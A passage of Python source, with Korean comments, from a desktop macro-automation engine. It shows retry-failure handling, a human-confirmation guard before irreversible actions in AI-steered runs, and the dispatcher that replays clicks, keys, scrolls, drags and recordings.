            if attempt > max_retry:
                break
            if getattr(self, "update_status", None):
                self.update_status(
                    f"⚠️ '{name}' 확인 실패 ('{cond_name}' "
                    f"{'안 사라짐' if expect_gone else '안 나타남'}) — {attempt}/{max_retry} 재시도")

        if not self.is_running:
            return

        on_fail = action.get("retry_on_fail", "continue")
        tail = {"continue": "그대로 진행합니다", "stop": "매크로를 정지합니다",
                "break_cycle": "이 사이클을 중단합니다"}.get(on_fail, "그대로 진행합니다")
        again = runs - 1       # 실제로 다시 실행한 횟수 - 붙여넣기는 다시 하지 않는데 '3번 재시도 후에도 실패'라고 했다
        if getattr(self, "update_status", None):
            self.update_status(f"❌ '{name}' {again}번 재시도 후에도 실패 — {tail}" if again
                               else f"❌ '{name}' 확인 실패 — {tail}")
        self._record_failure(
            "retry_exhausted",
            f"실행한 뒤 '{cond_name}'이(가) {'사라지지' if expect_gone else '나타나지'} 않았습니다.",
            detail={
                "성공 확인 조건": cond_name,
                "기대한 상태": "사라짐" if expect_gone else "나타남",
                "확인 제한 시간": f"{timeout:g}초",
                "재시도 횟수": f"{again}번 (모두 실패)" if again else "재시도하지 않음",
            },
            outcome=tail,
            action=action, mark=[cond_name, "gone" if expect_gone else "shown"])

        if on_fail == "stop":
            self.is_running = False
            raise MacroTriggerException()
        elif on_fail == "break_cycle":
            raise CycleBreakException()
        # "continue" -> 그냥 다음 액션으로

    IRREVERSIBLE_GO, IRREVERSIBLE_GO_ALL, IRREVERSIBLE_STOP = "진행", "이번 실행은 모두 진행", "정지"

    def _irreversible_reason(self, action):
        """되돌릴 수 없는 액션인 이유 또는 None. `${변수}`는 지금 값으로도 본다 - 버튼 이름·프로그램이 변수면 이름만
        보고는 '결제하기'·cmd.exe를 놓친다. 비밀은 펼치지 않고(이유가 화면·기록에 남는다), 모르는 이름은 그대로 둔다."""
        def fill(match):
            found, value = self._runtime_lookup(match.group(1).strip())
            return self._runtime_text(value) if found else match.group(0)
        return irreversible.reason(action, lambda text: PLACEHOLDER_RE.sub(fill, text))

    def _guard_irreversible(self, action):
        """AI가 이번 실행에서 길을 정했으면, 되돌릴 수 없는 액션(보내기·삭제·결제·명령 실행) 앞에서 사람에게 묻는다.

        AI가 실패를 건너뛰게 했거나 판단에 답한 뒤에는 화면이 예상과 다를 수 있다 - 틀린 방향으로 끝까지 가서
        메일을 보내거나 파일을 지우지 않게 한다(2026-11-29 외부 평가). 모든 액션이 여기를 지난다(_execute_single_action).
        물을 사람이 없는 실행이면 하지 않고 멈춘다. 휴대폰(텔레그램)으로는 멈추기만 고를 수 있다 -
        화면을 보고 정할 일이다. AI가 길을 정하지 않은 평소 실행은 묻지 않는다."""
        steered = self._ai_steered
        if not steered or self.dry_run or self._irreversible_ok_all or not self.is_running:
            return
        why = self._irreversible_reason(action)
        if not why:
            return
        what = self._describe_action_intent(action)
        prompt = (f"'{what}' 액션은 되돌릴 수 없는 동작으로 보입니다({why}). 이번 실행에서 {steered['by']}이(가) "
                  f"'{steered['what']}'에서 실행할 동작을 정했습니다 - 화면이 예상과 다를 수 있습니다. 화면을 확인하고 "
                  "실행할지 선택하세요.")

        def hold(reason_text):
            if self.update_status:
                self.update_status(f"⛔ {reason_text}")
            self._record_failure(
                "irreversible_hold", reason_text,
                detail={"되돌릴 수 없는 이유": why, "AI가 정한 곳": steered["what"], "정한 AI": steered["by"]},
                outcome="매크로 정지", action=action)
            self.is_running = False
            raise MacroTriggerException()

        if self.human_judgment_callback is None:
            hold(f"'{what}'은(는) 되돌릴 수 없는 액션인데 이번 실행에서 AI가 진행 방향을 정했고, 확인할 사람이 없어 하지 않고 정지합니다.")
        if self.update_status:
            self.update_status(f"⏸ {prompt}")
        cond = {"name": f"되돌릴 수 없는 액션: {action.get('name') or what}", "agent_prompt": prompt,
                "agent_checkpoint_id": f"irreversible:{action.get('name') or what}",
                "agent_executors": ["human"],
                "remote_exclude": [self.IRREVERSIBLE_GO, self.IRREVERSIBLE_GO_ALL]}
        res = self._request_judgment(cond, 0.0, internal_output={
            "type": "choice", "options": [self.IRREVERSIBLE_GO, self.IRREVERSIBLE_GO_ALL, self.IRREVERSIBLE_STOP]})
        if res is None:
            self.is_running = False
            raise MacroTriggerException()     # 사용자가 세웠다
        if res["status"] != "decided":
            hold(f"'{what}' 앞에서 확인을 받지 못해 하지 않고 정지합니다.")
        if res["value"] == self.IRREVERSIBLE_GO_ALL:
            self._irreversible_ok_all = True
        elif res["value"] != self.IRREVERSIBLE_GO:
            hold(f"사용자가 '{what}' 앞에서 정지를 선택했습니다.")
        if self.update_status:
            self.update_status(f"▶ 사용자가 확인해 '{what}'을(를) 진행합니다.")

    def _finish_action_run(self, action, started, interval):
        """액션 한 번이 끝났다: 걸린 시간을 알리고(화면의 '소요 시간', backend/action_times.py) 뒤의 대기를 한다."""
        callback = self.action_time_callback
        # 실패한 실행은 평균에 넣지 않는다 - 바로 실패한 0.1초나 '실패하면 묻기'의 답을 기다린 10분이 소요 시간으로 보였다.
        # 도중에 정지한 실행도 뺀다 - 10초짜리 액션이 0.7초로 보였다.
        if callback and self.is_running and not getattr(self, "_action_run_failed", False):
            try:
                callback(self.actions.get(action.get("id"), action), self._now() - started)
            except Exception as exc:
                self._log_and_notify("소요 시간을 기록하지 못했습니다", exc, once_key="action_time_note")
        self._step_run_done(action)
        self._sleep_with_check(interval, self.use_antiban)

    def _execute_single_action(self, action):
        if self.dry_run:
            self._dry_run_simulate_action(action)
            return
        if not self.is_running: return
        runs_done, self._action_runs_done = self._action_runs_done, 0      # 이어서 시작: 이 액션을 이미 몇 번 했나
        self._guard_irreversible(action)
        self._check_global_duration()
        self._wait_for_usable_screen()
        if not self.is_running: return

        atype = action["type"]
        # 창 바인딩: 상대 좌표 액션이면 여기서 한 번에 화면 좌표로 번역된다. 이 아래의 모든
        # 분기(클릭/드래그/스크롤/다중/녹화)는 번역된 coords만 보므로 개별 수정이 필요 없다.
        coords = self._resolve_action_coords(action)
        # 배경 입력(기능 #2): None이면 평소대로 pyautogui, 아니면 (hwnd, cl, ct)로 창에 직접
        # 메시지 전송. 화면 좌표에서 (cl, ct)를 빼면 client 좌표가 된다.
        bg = self._resolve_background_context(action)
        # 여기가 좌표가 최종 확정되는 유일한 자리다(창 기준 좌표도 이미 번역돼 있다).
        # 배경 입력은 창에 직접 보내므로 화면 밖이어도 정상 동작한다 - 그때는 안 본다.
        if bg is None and atype in self._COORD_ACTION_TYPES:
            self._warn_if_coords_offscreen(action, coords)
        # 대상이 관리자 권한이면 Windows가 입력을 조용히 막는다 - 좌표를 의심하기 전에 알린다.
        self._warn_if_input_blocked(action, coords, bg)
        action_loop_mode, action_loop_count, action_loop_duration = (
            self._action_loop_settings(action))
        
        action_start_time = self._now()
        action_run_count = runs_done if action_loop_mode == "count" and runs_done < action_loop_count else 0
        if self._is_own_step(action):
            self._step_moves(times=None if action_loop_mode == "duration" else action_loop_count, runs=action_run_count)
        
        while self.is_running:
            self._check_global_duration()
            if action_loop_mode == "duration" and self._now() - action_start_time >= action_loop_duration:
                break
            if action_loop_mode == "count" and action_run_count >= action_loop_count:
                break
            if action_loop_mode == "once" and action_run_count >= 1:
                break
            run_started = self._now()
            self._action_run_failed = False
            if atype not in self._STARTS_AT_INPUT and not self._changes_nothing(action):
                self._step_acts()
                if not self.is_running: break       # 적는 사이 정지했으면 하지 않는다
                
            if atype in ["single", "right", "middle"]:
                if len(coords) < 1: break
                x, y = coords[0]
                interval = self._calculate_action_wait_time(action, action_run_count)
                btn = "left" if atype == "single" else atype
                if self.use_antiban:
                    x, y = self._jittered_click_point(x, y)
                double = atype == "single" and action.get("double") is True
                if double:
                    self._send_double_click(x, y, bg)
                elif bg:
                    hwnd, cl, ct = bg
                    self._send_input(window_utils.send_background_click, hwnd, int(x) - cl, int(y) - ct, button=btn)
                else:
                    self._guard_bound_input((x, y))
                    self._send_input(pyautogui.click, x=int(x), y=int(y), button=btn)
                self._finish_action_run(action, run_started, interval)

            elif atype in ["scroll_up", "scroll_down"]:
                if len(coords) < 1: break
                interval = self._calculate_action_wait_time(action, action_run_count)
                amount = int(action.get("scroll_amount", 3))      # 휠 칸 수
                clicks = amount if atype == "scroll_up" else -amount
                if bg:
                    # WM_MOUSEWHEEL의 lParam은 client가 아니라 screen 좌표라(위 send 함수 주석
                    # 참고) 여기선 화면 좌표 coords[0]을 그대로 넘긴다 - (cl,ct)를 빼지 않는다.
                    hwnd, cl, ct = bg
                    sx, sy = coords[0]
                    self._send_input(window_utils.send_background_scroll, hwnd, int(sx), int(sy), clicks)
                elif action.get("use_fixed_position", True):
                    x, y = coords[0]
                    self._guard_bound_input((x, y))
                    # Windows의 pyautogui.scroll은 칸이 아니라 휠 값(한 칸 = 120)을 그대로 보낸다 - 배경 입력은 안에서 곱한다.
                    self._send_input(pyautogui.scroll, clicks * 120, x=int(x), y=int(y))
                else:
                    self._guard_bound_input(tuple(pyautogui.position()))
                    self._send_input(pyautogui.scroll, clicks * 120)
                self._finish_action_run(action, run_started, interval)
                
            elif atype == "key_down":
                key_val = normalize_key_name(action.get("key", ""))
                modifiers = action.get("modifiers", [])
                recorded_key = action.get("recorded_key_input") is True
                combo = "+".join(list(modifiers) + [key_val]) if modifiers and key_val else key_val
                interval = self._calculate_action_wait_time(action, action_run_count)
                if bg:
                    # 배경 입력도 앞으로 내보내는 쪽과 **같은 말을 해야 한다.** 예전에는
                    # 보낼 수 없는 키 이름이면 조용히 아무것도 안 보내고 넘어갔다 - 아래
                    # 주석이 설명하는 바로 그 사고가 배경 모드에서만 그대로 남아 있었다.
                    if not self._send_input(window_utils.send_background_key, bg[0], key_val, modifiers):
                        self._log_and_notify(
                            f"⌨️ 키 '{combo}'를 전송하지 못했습니다(배경 입력이 모르는 키 이름입니다)",
                            ValueError(key_val), once_key=f'bgkey_send:{combo}')
                        self._key_not_sent(action, combo)
                else:
                    # 여기서 조용히 넘어가면 **키가 하나도 안 눌렸는데 매크로는 성공한 것처럼**
                    # 계속 간다. keyboard 라이브러리는 모르는 키 이름에 ValueError를 낸다
                    # ("Key 'xxx' is not mapped to any known key") - 다른 PC로 옮긴 매크로,
                    # 배열이 다른 키보드, AI가 쓴 .ams의 키 이름 오타에서 실제로 난다.
                    # 사용자에게는 "글자가 안 쳐진다"로만 보여서 대상 프로그램을 의심하게 된다.
                    self._guard_bound_input()
                    self._note_input_target()
                    note_injected_keys(combo)
                    try:
                        if recorded_key and action_run_count == 0 and ("ime_hangul" in action or "keyboard_layout" in action):
                            self._match_recorded_ime(action)
                            self._note_layout_change(action)
                        if not modifiers and window_utils.is_hangul_toggle_key(key_val):
                            self._send_input(window_utils.tap_hangul_key)      # 한/영 - Alt로 들어가지 않게(_press_replay_key와 같다)
                        elif not recorded_key and not modifiers and types_as_character(key_val):
                            self._send_input(keyboard.write, key_val, exact=True)     # 글자로 친다 - 자판 배치·Shift와 상관없이 그 글자
                        else:
                            self._send_input(keyboard.press_and_release, replay_key_code(combo))
                    except MacroTriggerException:
                        raise
                    except Exception as e:
                        self._log_and_notify(
                            f"⌨️ 키 '{combo}'를 전송하지 못했습니다(이 PC에서 알 수 없는 키일 수 있습니다)",
                            e, once_key=f'key_send:{combo}')
                        self._key_not_sent(action, combo)
                self._finish_action_run(action, run_started, interval)

            elif atype == "paste":
                self._paste_text(action, bg)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)

            elif atype == "capture_value":
                # 입력을 내보내지 않는 액션이다(화면을 읽거나 클립보드를 볼 뿐).
                # 그래서 배경 입력(bg)과도 무관하다.
                self._capture_value(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)

            elif atype == "text_edit":
                # 변수에 값 저장과 마찬가지로 입력을 내보내지 않는 액션이라 배경 입력(bg)과 무관하다.
                self._text_edit(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)

            elif atype == "close_window":
                self._close_window_action(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)

            elif atype == "ui_element":
                # 🧩 앱 화면 요소: 창 안에서 종류·이름으로 찾아 누르기·값 넣기(ui_elements). 좌표가 없다.
                self._ui_element_action(action, bg)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)

            elif atype in ["multi", "record"]:
                intervals = self._recording_list(action, "intervals")
                interval_units = self._recording_list(action, "interval_units")
                buttons = self._recording_list(action, "buttons")
                keys_list = self._recording_list(action, "keys")
                durations = self._recording_list(action, "durations")
                # 상대 좌표 액션이면 경로도 함께 번역해야 한다 - _resolve_action_paths 주석 참고.
                paths = self._resolve_action_paths(action)
                if paths is None:
                    break
                paths = paths or [None] * len(coords)
                playback_speed = self._recording_playback_speed(action)
                ime_matched = False
                # Boosts the Windows system timer to 1ms resolution for this whole action's
                # playback (see _timer_resolution_boost) - without it, every short _sleep_with_check
                # call below (hold-time, inter-point gap) silently floors at the ~15.6ms default
                # scheduler tick regardless of how small the recorded gap actually was, and that
                # inflation compounds across potentially hundreds of points - this is why a
                # screen recording with many fast clicks played back noticeably slower than it
                # was actually recorded.
                with self._timer_resolution_boost(), (nullcontext() if bg else self._replaying_recorded_keys()):
                    for i, (x, y) in enumerate(coords):
                        if not self.is_running: break
                        self._check_global_duration()

                        btn = buttons[i] if i < len(buttons) else "left"
                        if btn in ("key_tap", "key_down") and not ime_matched:
                            # 첫 키 직전 - 앞의 클릭으로 입력할 칸이 앞에 나온 뒤에 맞춘다.
                            ime_matched = True
                            if not bg:
                                self._match_recorded_ime(action)
                                self._replay_ime_fixed = isinstance(action.get("ime_hangul"), bool)
                                self._note_layout_change(action)
                        key_val = normalize_key_name(keys_list[i]) if i < len(keys_list) else ""
                        dur_ms = durations[i] if i < len(durations) else 100.0
                        dur_sec = self._recording_delay(
                            action, dur_ms, "ms", playback_speed, 100.0, "누름 시간")
                        path = paths[i] if i < len(paths) else None

                        if btn == "double":
                            if self.use_antiban:
                                x, y = self._jittered_click_point(x, y)
                            self._send_double_click(x, y, bg)
                        elif btn in ["left", "right", "middle"]:
                            click_point = (x, y)
                            if not bg and action.get("click_snaps") and self._snap_scale_matches(action):
                                raw_coords = action.get("coords") or []
                                raw = raw_coords[i] if i < len(raw_coords) else None
                                click_point = self._run_retrying(
                                    lambda checked: self._verify_recorded_click(checked, raw, btn, x, y, slot=i),
                                    action,
                                )
                                if not self.is_running:
                                    break
                            if click_point is not None:
                                x, y = click_point
                                if self.use_antiban:
                                    x, y = self._jittered_click_point(x, y)
                                if bg:
                                    bh, bcl, bct = bg
                                    self._send_input(window_utils.send_background_mouse_down,
                                                     bh, int(x) - bcl, int(y) - bct, button=btn)
                                    try:
                                        self._sleep_with_check(dur_sec, False)
                                    finally:
                                        window_utils.send_background_mouse_up(
                                            bh, int(x) - bcl, int(y) - bct, button=btn)
                                else:
                                    self._guard_bound_input((x, y))
                                    self._send_input(pyautogui.mouseDown, x, y, button=btn)
                                    with self._holding_button(btn):
                                        self._sleep_with_check(dur_sec, False)
                        elif btn == "key_down":
                            # 배경 입력은 send_background_key가 down+up을 한 번에 보내므로 여기서
                            # 눌렀다 떼고, 짝을 이루는 key_up 슬롯은 아래에서 건너뛴다(배경 홀드는
                            # 드물고 클래식 컨트롤엔 통합 전송이 더 안정적이다).
                            if bg:
                                if not self._send_input(window_utils.send_background_key, bg[0], key_val):
                                    self._step_failed(action, 
                                        f"⌨️ 키 '{key_val}'를 전송하지 못했습니다(배경 입력이 모르는 키 이름입니다)",
                                        ValueError(key_val), once_key=f'bgkey_press:{key_val}')
                            else:
                                try:
                                    self._press_replay_key(key_val)
                                except Exception as e:
                                    self._step_failed(action, 
                                        f"⌨️ 키 '{key_val}'를 누르지 못했습니다", e,
                                        once_key=f'key_press:{key_val}')
                        elif btn == "key_up":
                            if bg:
                                pass  # 배경 모드는 key_down에서 이미 up까지 보냄
                            else:
                                # 떼기 실패는 더 나쁘다 - 키가 눌린 채로 남아 그 뒤의 모든 입력에 섞인다
                                # (Shift가 물리면 그때부터 전부 대문자가 된다).
                                try:
                                    self._release_replay_key(key_val)
                                except Exception as e:
                                    self._step_failed(action, 
                                        f"⌨️ 키 '{key_val}'를 떼지 못했습니다(눌린 채로 남을 수 있습니다)",
                                        e, once_key=f'key_release:{key_val}')
                        elif btn == "key_tap":
                            # 눌렀다 떼기를 한 스텝으로. key_down만 있고 짝이 없는 상태와 달리
                            # 여기서 반드시 release까지 하므로 키가 눌린 채 남지 않는다.
                            if bg:
                                if not self._send_input(window_utils.send_background_key, bg[0], key_val):
                                    self._step_failed(action, 
                                        f"⌨️ 키 '{key_val}'를 전송하지 못했습니다(배경 입력이 모르는 키 이름입니다)",
                                        ValueError(key_val), once_key=f'bgkey_tap:{key_val}')
                            else:
                                try:
                                    self._press_replay_key(key_val)
                                    if dur_sec > 0:
                                        self._sleep_with_check(dur_sec, False)
                                    self._release_replay_key(key_val)
                                except Exception as e:
                                    # 눌렀다 떼는 도중 실패했다. 떼는 것부터 확실히 하고(안 그러면 키가 물린다),
                                    # 그 다음에 사용자에게 알린다. 알림 때문에 키가 물린 채 남으면 안 된다.
                                    try:
                                        self._release_replay_key(key_val)
                                    except Exception:
                                        pass
                                    self._step_failed(action, 
                                        f"⌨️ 키 '{key_val}'를 눌렀다 떼지 못했습니다", e,
                                        once_key=f'key_tap:{key_val}')
                        elif btn == "move":
                            # 버튼 없이 커서만 옮긴다(hover). 배경 입력에는 대응되는 개념이 없어
                            # (메시지로 커서를 옮기는 건 그 창에만 의미가 없다) 그때는 건너뛴다.
                            if not bg:
                                if self.use_antiban:
                                    x += random.randint(-2, 2)
                                    y += random.randint(-2, 2)
                                self._send_input(pyautogui.moveTo, x, y)
                        elif btn in ["scroll_up", "scroll_down"]:
                            if bg:
                                # WM_MOUSEWHEEL lParam은 screen 좌표 - x,y(화면)를 그대로.
                                self._send_input(window_utils.send_background_scroll, bg[0], int(x), int(y), 1 if btn == "scroll_up" else -1)
                            else:
                                clicks = 120 if btn == "scroll_up" else -120
                                self._guard_bound_input((x, y))
                                # Windows sends a wheel delta to the cursor; the wheel call cannot move it.
                                self._send_input(pyautogui.moveTo, int(x), int(y))
                                self._send_input(pyautogui.scroll, clicks)
                        elif btn == "drag":
                            if not path and i + 1 < min(len(coords), len(buttons)) and buttons[i + 1] == "drag_end":
                                path = [(x, y), coords[i + 1]]
                            if bg:
                                # 배경 드래그는 부드러운 경로 대신 시작→끝 직선(메시지 기반이라
                                # 정밀 타이밍이 무의미). path가 있으면 양끝만 쓴다.
                                bh, bcl, bct = bg
                                sp = path[0] if path else (x, y)
                                epd = path[-1] if path else (x, y)
                                self._send_input(window_utils.send_background_drag,
                                    bh, (int(sp[0]) - bcl, int(sp[1]) - bct),
                                    (int(epd[0]) - bcl, int(epd[1]) - bct))
                            elif path:
                                start_x, start_y = path[0]
                                if self.use_antiban:
                                    start_x, start_y = self._jittered_click_point(start_x, start_y)
                                self._guard_bound_input((start_x, start_y))
                                self._send_input(pyautogui.moveTo, start_x, start_y)
                                self._send_input(pyautogui.mouseDown, button='left')
                                with self._holding_button('left'):
                                    num_pts = len(path)
                                    if num_pts > 1:
                                        start_time_pts = self._now()
                                        target_duration = self._recorded_path_duration(dur_sec)
                                        last_x, last_y = start_x, start_y

                                        while self.is_running:
                                            self._check_global_duration()
                                            self._check_and_handle_trigger()
                                            elapsed = self._now() - start_time_pts
                                            if elapsed >= target_duration:
                                                break

                                            ratio = elapsed / target_duration
                                            idx = int(ratio * (num_pts - 1))
                                            idx = max(0, min(num_pts - 1, idx))

                                            px, py = path[idx]
                                            if self.use_antiban:
                                                px += random.randint(-1, 1)
                                                py += random.randint(-1, 1)

                                            if (px, py) != (last_x, last_y):
                                                self._send_input(pyautogui.moveTo, px, py)
                                                last_x, last_y = px, py
                                            time.sleep(0.002)

                                    if self.is_running:
                                        end_x, end_y = path[-1]
                                        if self.use_antiban:
                                            end_x += random.randint(-2, 2)
                                            end_y += random.randint(-2, 2)
                                        self._send_input(pyautogui.moveTo, end_x, end_y)
                            else:
                                self._guard_bound_input((x, y))
                                self._send_input(pyautogui.mouseDown, x, y, button='left')
                                with self._holding_button('left'):
                                    self._sleep_with_check(dur_sec, False)
                        elif btn == "drag_end":
                            pass
                        else:
                            self._perform_click(x, y, self.use_antiban)

                        step_interval = intervals[i] if i < len(intervals) else self.interval
                        step_unit = interval_units[i] if i < len(interval_units) else "s"
                        step_interval = self._recording_delay(
                            action, step_interval, step_unit, playback_speed,
                            self.interval, "지점 간격")
                        # 지점 사이 간격에는 '매번 조금씩 다르게'의 0~0.2초를 **더하지 않는다.**
                        # 녹화한 간격은 사람이 만든 것이라 이미 제각각이고, 지점이 100개면 평균
                        # 10초가 붙어 녹화보다 두 배쯤 느리게 재생됐다(실측: 113개 지점, 11.8초 → 약 23초).
                        # 액션이 끝난 뒤의 대기에는 예전처럼 더한다 - 반복할 때마다 조금씩 달라진다.
                        self._sleep_with_check(step_interval, False)

                # The recorded points' own inter-point gaps (`intervals[i]` above, usually
                # sub-second) are a DIFFERENT concept from this action's own "간격" setting (the
                # cycle-step modal's interval/interval_mode/interval_unit fields - the wait AFTER
                # this whole action, before the cycle moves to the next step). Every other action
                # type (single/scroll/key_down/drag below) applies that via
                # _calculate_action_wait_time, but this branch never did, so a record/multi
                # action's configured wait (e.g. "90초 대기 후 다음 단계") was silently skipped
                # entirely - the cycle moved on immediately once the recording finished replaying.
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)

            elif atype == "launch":
                # ▶️ 프로그램 실행. **끝날 때까지 기다리지 않는다** - 기다리는 것은 신호 조건의
                # 몫이다(화면 인식 클릭이 대기를 트리거에 맡긴 것과 같은 분리). 여기서 붙잡고 있으면
                # 프로그램이 안 끝날 때 매크로 전체가 멈춰버리고 F10도 안 먹는다.
                self._launch_program(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "browser":
                self._run_retrying(self._browser_control, action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "window_ctl":
                # on_error=ask에서 '다시 시도'를 고르면 같은 단계를 다시 한다(창 기다리기).
                self._run_retrying(self._window_control, action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "process_ctl":
                self._run_retrying(self._process_control, action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "screenshot":
                self._save_screenshot(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "notify":
                self._notify_action(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "file_op":
                # 화면 입력을 내보내지 않으므로 배경 입력(bg)과 무관하다.
                self._run_retrying(self._file_operation, action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "run_command":
                # ▶️ 프로그램 실행과 달리 **기다렸다가 결과를 받는다**(_run_command 주석 참고).
                # 화면 입력을 내보내지 않으므로 배경 입력(bg)과는 무관하다.
                self._run_retrying(self._run_command, action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "ai_task":
                # 🤖 AI에게 일을 맡기고 끝날 때까지 기다린다. 성공 확인 재시도를 하지 않는다 - 같은 일을 두 번 시키지 않게.
                self._run_ai_task(action)
                interval = self._calculate_action_wait_time(action, action_run_count)
                self._finish_action_run(action, run_started, interval)
            elif atype == "find_click":
                # 저장된 고정 좌표 대신 실행 시점에 화면에서 대상을 찾아 그 위치를 클릭한다.
                # 대기/등장 감시는 트리거의 몫이라(설계상 분리) 여기선 순수하게 찾고→클릭만 한다.
                if action.get("repeat_mode") == "duration":
                    # 지정 시간 동안, 대상이 화면에 뜰 때마다 반복해서 (설정대로 하나/전부) 클릭한다.
                    # 못 찾는 스캔은 "아직 안 뜬 것"이라 정상이므로 not_found 처리 없이 계속 스캔한다.
                    # 0이나 음수면 "지정 시간 동안 반복"이 **한 번도 안 돌고** 끝난다.
                    # 간격이 0이면 반대로 쉬지 않고 돌며 같은 자리를 초당 수십 번 누른다.
                    # 화면 입력칸은 막지만 스크립트·AI·예전 파일은 그 칸을 안 거친다.
                    fc_dur = self._positive_or_default(
                        action.get("repeat_duration", 10.0), 10.0) * unit_to_seconds_multiplier(
                        action.get("repeat_duration_unit", "s"))
                    scan_interval = self._positive_or_default(action.get("scan_interval", 0.3), 0.3)
                    fc_start = self._now()
                    while self.is_running:
                        self._check_global_duration()
                        if self._now() - fc_start >= fc_dur:
                            break
                        self._find_click_do_clicks(action, bg)  # 찾으면 클릭, 없으면 아무것도 안 함
                        self._sleep_with_check(scan_interval, self.use_antiban)
                    interval = self._calculate_action_wait_time(action, action_run_count)
                    self._finish_action_run(action, run_started, interval)
                else:
                    # 한 번만: 한 번 스캔해 찾으면 클릭, 못 찾으면 건너뜀/정지.
                    matches = self._find_all_matches(action)
                    if not self.is_running:
                        break       # 찾는 동안 사용자가 정지했다. 못 찾은 것이 실패가 아니고, 찾았어도 누르지 않는다.
                    if not matches:
                        nf = action.get("not_found_action", "skip")
                        if self.update_status:
                            self.update_status(
                                f"🔍 '{action.get('name', '화면 인식 클릭')}': 대상을 화면에서 찾지 못했습니다 "
                                f"({'정지' if nf == 'stop' else '건너뜀'}).")
                        self._record_failure(
                            "target_not_found",
                            "저장된 대상을 현재 화면에서 찾지 못했습니다.",
                            detail=self._last_find_diag,
                            outcome="매크로 정지" if nf == "stop" else "이 액션을 건너뜀",
                            action=action)
                        if nf == "stop":
                            self.is_running = False
                            raise MacroTriggerException()
                        break  # 건너뜀: 이 액션 루프를 끝내고 다음 단계로
                    self._find_click_do_clicks(action, bg, matches=matches)
                    interval = self._calculate_action_wait_time(action, action_run_count)
                    self._finish_action_run(action, run_started, interval)

            elif atype == "drag":
                if len(coords) < 2: break
                start_x, start_y = coords[0]
                end_x, end_y = coords[1]
                
                if self.use_antiban:
                    start_x, start_y = self._jittered_click_point(start_x, start_y)
                    end_x, end_y = self._jittered_click_point(end_x, end_y)

                duration = action.get("drag_duration", action.get("duration", 0.5))
                if self.use_antiban:
                    duration += random.uniform(-0.1, 0.1)
                    duration = max(0.05, duration)

                interval = self._calculate_action_wait_time(action, action_run_count)
                if bg:
                    hwnd, cl, ct = bg
                    self._send_input(window_utils.send_background_drag,
                        hwnd, (int(start_x) - cl, int(start_y) - ct),
                        (int(end_x) - cl, int(end_y) - ct))
                else:
                    self._drag_interruptible((start_x, start_y), (end_x, end_y), duration)
                self._finish_action_run(action, run_started, interval)

            else:
                # **모르는 종류는 조용히 지나가면 안 된다.** 위 갈래를 전부 빗나가면
                # 이 액션은 아무 일도 안 하는데, 실행 기록에는 다른 액션과 똑같이 한 칸을
                # 차지한다. 사용자에게는 "한 단계만 안 먹는다"로 보이고, 어느 단계인지도
                # 왜인지도 알 수 없다 - 형제인 반복 방식·대기 방식·트리거 동작은 이미
                # 모르는 값을 만나면 말해준다.
                #
                # 어떻게 들어오나: 손으로 고친 저장 파일, 예전 버전에서 쓰던 이름,
                # AI가 쓴 매크로의 오타.
                self._log_and_notify(
                    f"'{action_display_name(action)}'의 종류 '{atype}'을(를) 알 수 없어"
                    f" 이 액션을 건너뜁니다",
                    ValueError(bad_value_note(atype)),
                    once_key=f"action_unknown_type:{atype!r}")
                self._record_failure(
                    "unknown_action_type",
                    f"'{action_display_name(action)}'의 종류를 알 수 없습니다.",
                    detail=bad_value_note(atype), outcome="이 액션을 건너뜀",
                    action=action)
                break

            action_run_count += 1

    def _rehearsal_clicking_web_steps(self):
        """이 매크로에서 리허설 '전부 실제로'일 때 실제로 누르거나 입력하게 되는 웹 단계 수(읽기·이동·확인·기다리기는 뺀다)."""
        from backend.app_browser import READ_ONLY_OPS
        return sum(1 for a in (self.actions or {}).values()
                   if isinstance(a, dict) and a.get("type") == "browser"
                   and (a.get("op") or "click") not in READ_ONLY_OPS)

    def _note_rehearsal_web_all(self):
        """🔍 리허설 첫머리에 '전부 실제로'를 다시 알린다. 이 설정은 앱 전체에 남아, 지난주 시험하려고 켜 둔 것이 삭제·제출이
        든 다른 매크로의 리허설에서도 실제로 눌렀다(실사용 검토 2026-12-01). 사람이 시작한 리허설만 웹 단계를 해 본다 -
        AI가 시작한 리허설은 웹 단계를 건너뛰므로(_rehearsal_web_plan) 알릴 것이 없다. 앱 창은 시작 전에 따로 묻는다."""
        if getattr(self, "rehearsal_origin", "agent") != "human" or self.rehearsal_browser_mode != "all":
            return
        count = self._rehearsal_clicking_web_steps()
        if count:
            self._emit_dry_run("log", f"⚠️ 웹 액션 리허설이 '전부 실제로'입니다 - 누르기·입력 {count}곳을 RUNNIVE 브라우저에서 실제로 합니다. "
                                      "되돌리려면 ⚙️ 설정 → 실행 → 리허설에서 웹페이지 액션을 '조회·이동만 실제로'로 변경하세요.")

    def _emit_dry_run(self, kind, message, **extra):
        """Push a dry-run log line or question to the frontend via the WebSocket bridge
        wired up in backend/server.py (see engine.dry_run_event_callback).

        extra는 화면이 더 잘 그리라고 붙이는 정보다(예: browser=웹 단계 리허설 결과). message만으로도
        뜻이 통해야 한다 - AI 실행 기록(agent_runtime)은 message만 읽는다."""
        if not extra.get("round"):
            self._dry_run_emitted = getattr(self, "_dry_run_emitted", 0) + 1
        if getattr(self, "dry_run_event_callback", None):
            try:
                self.dry_run_event_callback({"kind": kind, "message": message, **extra})
            except Exception:
                pass

    def _dry_run_round_marker(self, key, what, mode, done, total=None):
